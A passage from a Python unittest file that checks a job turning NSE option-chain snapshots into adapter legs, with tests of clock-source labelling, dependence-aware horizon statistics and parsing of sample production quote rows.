        out = leg_mod.normalize_snapshot(dict(row, saved_now_ms=1_000_000), strict=False)
        self.assertIn("NO_USABLE_LEGS", out["reasons"])                 # refused explicitly, never given an invented contract identity
        self.assertFalse(out["legs"])
        self.assertEqual(job._tok(None), None); self.assertEqual(job._tok("NSE_FO|59962"), 59962); self.assertEqual(job._tok("x"), None)

    def test_clock_provenance_is_labelled_and_source_received_at_is_not_treated_as_a_clock(self):
        """MarketWatchService.appendFullChainSlice writes source_received_at = pollTs (the device wall clock at fetch): it is a copy, not an independent
        receipt time, and no exchange timestamp exists. The job no longer selects it, and the report says which clock every usable snapshot used."""
        self.assertNotIn("source_received_at", job.TABLE_SELECT)
        rep = self.run_job(publish=False)
        cp = rep["adapter_evidence"]["clock_provenance"]
        self.assertIn(job.CLOCK_TABLE, cp["usable_snapshots_by_clock_source"])
        self.assertGreater(cp["usable_snapshots_by_clock_source"][job.CLOCK_TABLE], 0)
        self.assertIn("cannot detect", cp["note"])
        self.assertEqual(cp["availability_rule"], "device poll clock (DEVICE_POLL_CLOCK_RESEARCH_PROXY)")

    def test_the_report_carries_dependence_aware_evidence_for_multi_session_horizons(self):
        rep = self.run_job(publish=False)
        hs = rep["coverage"][rep["expiries"][0]]["horizons"]
        multi = [n for n in hs if n.startswith("sessions_") and hs[n].get("status") == "OK"]
        self.assertTrue(multi)
        for n in multi:
            d = hs[n]["dependence"]
            self.assertLessEqual(d["non_overlapping_windows"], hs[n]["n_independent_sessions"])
            if d["n_eff_hac"] is not None:
                self.assertLessEqual(d["n_eff_hac"], d["n_entry_sessions"] + 1e-9)
        self.assertNotIn("dependence", hs["60m"])

    def test_real_production_rows_parse_into_adapter_legs(self):
        # LITERAL rows copied from the production table (market data, 2026-12-04 10:10:05 UTC, expiry 2026-12-29), nothing synthetic
        real = [{"poll_ts": "2026-12-04T10:10:05+00:00", "expiry": "2026-12-29", "strike": s, "option_type": t, "bid": b, "ask": a,
                 "instrument_key": k, "iv": v, "source_received_at": "2026-12-04T10:10:05+00:00"}
                for (s, t, b, a, k, v) in [
                    (64200, "CE", 1280.75, 1298.8, "NSE_FO|59962", 16.06), (64200, "PE", 949, 955, "NSE_FO|59968", 16.89),
                    (64300, "CE", 1225.1, 1243, "NSE_FO|59969", 15.98), (64300, "PE", 991.2, 997, "NSE_FO|59970", 16.8),
                    (64400, "CE", 1181.75, 1185.9, "NSE_FO|59971", 16.11), (64400, "PE", 1034.65, 1039, "NSE_FO|59972", 16.86),
                    (64500, "CE", 1131.05, 1136.75, "NSE_FO|53248", 16.09), (64500, "PE", 1095, 1097.2, "NSE_FO|53249", 16.86),
                    (64600, "CE", 1071.5, 1080.9, "NSE_FO|59973", 16.05), (64600, "PE", 1126.1, 1146.8, "NSE_FO|59974", 16.7)]]
        target = ms.ist_to_ms(datetime(2026, 12, 4, 15, 40, tzinfo=ms.IST))                      # 10:10 UTC == 15:40 IST
        rows = job.rows_from_table_slot("2026-12-04", target, real)
        self.assertEqual(len(rows), 1)
        r = rows[0]
        self.assertEqual((r["expiry"], r["session_date"]), ("2026-12-29", "2026-12-04"))
        self.assertEqual(len(r["legs"]), 5)
        self.assertEqual(r["legs"][2][:5], [64400.0, 1181.75, 1185.9, 16.11, 59971])
        self.assertAlmostEqual(r["sql_forward"], 64470.0, delta=100.0)                           # parity forward from 5 strikes only (futures mid was 64470)
        self.assertEqual(job.rows_from_table_slot("2026-12-04", target + 3_600_000, real), [])   # outside the slot tolerance


if __name__ == "__main__":
    unittest.main()
